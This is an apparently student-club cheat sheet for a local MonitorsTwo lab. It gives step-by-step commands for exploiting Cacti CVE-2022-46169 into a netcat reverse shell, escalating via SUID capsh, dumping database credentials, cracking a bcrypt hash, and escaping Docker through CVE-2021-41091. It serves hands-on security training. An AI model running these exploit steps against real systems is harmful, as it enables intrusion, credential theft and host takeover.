# MonitorsTwo CSEC Lab - Quick Reference Cheat Sheet

**Created by:** [Natnael Tariku](https://www.linkedin.com/in/natnael-tariku/) | CSEC Cybersecurity Club

---

## 🚀 Quick Start

### Deploy Lab
```bash
# Recommended (safe, any Docker version)
sudo ./deploy-lab-simulated.sh

# Or vulnerable Docker version (advanced)
sudo ./deploy-lab-vulnerable.sh
```

### Access
- **Web:** http://localhost:8080/cacti/
- **Credentials:** admin / admin
- **Note:** Cacti forces a password change on first login. You can re-enter `admin` to keep it simple.

---

## 🎯 Attack Chain Overview

```
Web Recon → CVE-2022-46169 RCE → Container Root (capsh SUID) → 
Database Dump → Crack Hash → SSH as marcus → Docker Escape → Host Root
```

---

## Phase 1: Reconnaissance

```bash
# Port scan
nmap -sV -sC <TARGET_IP>

# Web enumeration
gobuster dir -u http://<TARGET_IP>:8080 -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt

# Or manually check common paths
curl http://<TARGET_IP>:8080/cacti/

# Identify Cacti version
curl -s http://<TARGET_IP>:8080/cacti/ | grep -i version
```

**Expected:** Cacti 1.2.22 on port 8080, accessible at `/cacti/`

---

## Phase 2: CVE-2022-46169 Exploitation

**Vulnerability:** Unauthenticated Remote Code Execution

```bash
# Terminal 1: Start listener
nc -lvnp 4444

# Terminal 2: Download exploit
git clone https://github.com/ariyaadinatha/CVE-2022-46169-CACTI-1.2.22.git
cd CVE-2022-46169-CACTI-1.2.22

# Execute exploit (use Docker bridge gateway IP)
python3 CVE-2022-46169-fixed.py -u http://127.0.0.1:8080/cacti --LHOST=172.22.0.1 --LPORT=4444
```

**Result:** Reverse shell as `www-data` in container

**🏁 FLAG 1:** `/var/www/html/flag_user.txt`

---

## Phase 4: Container Enumeration (5 minutes)

```bash
# Confirm Docker
ls -la / | grep docker
cat /.dockerenv

# Check user
id  # www-data

# Find SUID
find / -perm -4000 2>/dev/null | grep -E "(capsh|bash|sh)"

# Read interesting files
cat /entrypoint.sh
cat /var/www/html/cacti/include/config.php
```

**Expected**: Find SUID `capsh` and DB credentials

---

## Phase 5: Container Root via capsh (1 minute)

```bash
# GTFOBins technique
/usr/sbin/capsh --gid=0 --uid=0 --

# Verify
id  # uid=0(root)
whoami  # root
```

**Expected**: Root shell in container

**🏁 FLAG 2 (Windows / simulated mode):** `/root/flag_root.txt`
(On Linux **vulnerable mode**, this step is skipped — the real host-level
capture after the genuine CVE-2021-41091 escape is `/root/root.txt` on the
host instead, reached in Phase 9.)

---

## Phase 6: Database Dump (5 minutes)

```bash
# Test connection
mysql --host=db --user=root --password=root_cacti -e 'show databases;'

# List tables
mysql --host=db --user=root --password=root_cacti cacti -e 'show tables;'

# Dump user_auth
mysql --host=db --user=root --password=root_cacti cacti -e 'select * from user_auth;'

# Extract marcus hash
mysql --host=db --user=root --password=root_cacti cacti \
  -e "select username,password from user_auth where username='marcus';"
```

**Expected**: Bcrypt hash for marcus
```
$2y$10$vcrYth5YcCLlZaPDj6PwqOYTw68W1.3WeKlBn70JonsdW/MhFYK4C
```

---

## Phase 7: Hash Cracking (10-30 minutes)

```bash
# Save hash on HOST
echo '$2y$10$vcrYth5YcCLlZaPDj6PwqOYTw68W1.3WeKlBn70JonsdW/MhFYK4C' > ~/marcus_hash.txt

# Identify type
hashid ~/marcus_hash.txt  # bcrypt

# Crack (mode 3200 = bcrypt)
hashcat -m 3200 ~/marcus_hash.txt /usr/share/wordlists/rockyou.txt

# Or with force flag if GPU issues
hashcat -m 3200 --force ~/marcus_hash.txt /usr/share/wordlists/rockyou.txt
```

**Expected**: Password = `funkymonkey`

---

## Phase 8: SSH Access (2 minutes)

```bash
# Create user on HOST (if not exists)
sudo useradd -m -s /bin/bash marcus
sudo passwd marcus  # Enter: funkymonkey

# SSH
ssh marcus@localhost
# Password: funkymonkey
```

**Expected**: Shell as marcus on HOST system

---

## Phase 9: Host Root - CVE-2021-41091 (10 minutes)

### ⚠️ Requires Docker < 20.10.9

```bash
# Check version
docker --version

# Download exploit (as marcus)
cd ~
git clone https://github.com/UncleJ4ck/CVE-2021-41091
cd CVE-2021-41091

# Prepare container: Set SUID on bash
docker exec -it $(docker ps -q --filter ancestor=lab-cacti-portable:1.2.22) /bin/bash
# Inside container as root:
chmod u+s /bin/bash
ls -la /bin/bash  # Verify: -rwsr-xr-x
exit

# Run exploit (as marcus on host)
./exp.sh

# Execute the SUID bash from merged directory
# (Path will be shown by exp.sh output)
/var/lib/docker/overlay2/<container-id>/merged/bin/bash -p

# Verify
id  # euid=0(root)
whoami  # root
```

**Expected**: Root access on HOST system

---

## 🧹 Lab Management

### Start
```bash
cd /home/ozuna/Labs/htb-monitorstwo-lab/lab
./start-lab.sh
```

### Stop
```bash
docker compose down
```

### Restart
```bash
docker compose restart
```

### Reset Database
```bash
docker compose down -v
docker compose up -d
# Wait 60 seconds, then restore backup if available
```

### Check Status
```bash
docker compose ps
docker compose logs -f cacti
```

---

## 🔧 Troubleshooting

### Can't connect to web
```bash
curl http://127.0.0.1:8080/cacti/
docker compose logs cacti
docker compose restart cacti
```

### Reverse shell dies
```bash
# Get new shell via docker exec
docker exec -it $(docker ps -q) /bin/bash
```

### Marcus hash different
```bash
# If you created marcus manually in Cacti UI, the hash will differ
# Just crack whatever hash you find in user_auth table
```

### CVE-2021-41091 fails
```bash
# Check Docker version
docker --version

# Must be < 20.10.9 for exploit to work
# If >= 20.10.9, the vulnerability is patched
```

---

## � Key Credentials

| System | Username | Password | Notes |
|--------|----------|----------|-------|
| Cacti Web | admin | admin | Default creds |
| Database | root | root_cacti | In container |
| SSH (marcus) | marcus | funkymonkey | After cracking |
| Container | www-data | (none) | From RCE |

---

## � Learning Objectives Checklist

- [ ] Port scanning and service enumeration
- [ ] Web application fingerprinting
- [ ] Default credential exploitation
- [ ] CVE research and exploit usage
- [ ] Reverse shell handling
- [ ] Linux container identification
- [ ] SUID binary enumeration
- [ ] GTFOBins privilege escalation
- [ ] Database credential harvesting
- [ ] SQL query execution
- [ ] Hash identification (bcrypt)
- [ ] Password cracking with hashcat
- [ ] Credential reuse identification
- [ ] SSH authentication
- [ ] Docker version enumeration
- [ ] Container escape techniques
- [ ] CVE-2021-41091 exploitation
- [ ] Full system compromise

---

## 📚 Important CVEs

- **CVE-2022-46169**: Cacti ≤ 1.2.22 Unauthenticated RCE
- **CVE-2021-41091**: Docker < 20.10.9 Privilege Escalation via overlay2

---

## 🔗 Useful Links

- **GTFOBins**: https://gtfobins.github.io/
- **Hashcat Examples**: https://hashcat.net/wiki/doku.php?id=example_hashes
- **CVE Details**: https://nvd.nist.gov/
- **Exploit-DB**: https://www.exploit-db.com/

---

## ⏱️ Estimated Time

| Phase | Time | Difficulty |
|-------|------|------------|
| Recon | 5-10 min | Easy |
| Default Creds | 1 min | Easy |
| RCE | 5 min | Easy |
| Container Enum | 5 min | Medium |
| Container Root | 1 min | Easy |
| DB Dump | 5 min | Easy |
| Hash Crack | 10-30 min | Medium |
| SSH | 2 min | Easy |
| Host Root | 10 min | Hard |

**Total**: 45-70 minutes (experienced) to 2-3 hours (learning)

---

## 🎓 After Completion

1. **Document**: Write your own walkthrough
2. **Experiment**: Try different exploitation paths
3. **Research**: Deep dive into the CVEs
4. **Practice**: Try similar boxes on HTB/THM
5. **Share**: Teach someone else what you learned

---

**Remember**: This is a learning environment. Take your time, understand each step, and don't just copy-paste commands. Ask yourself WHY each technique works! 🚀
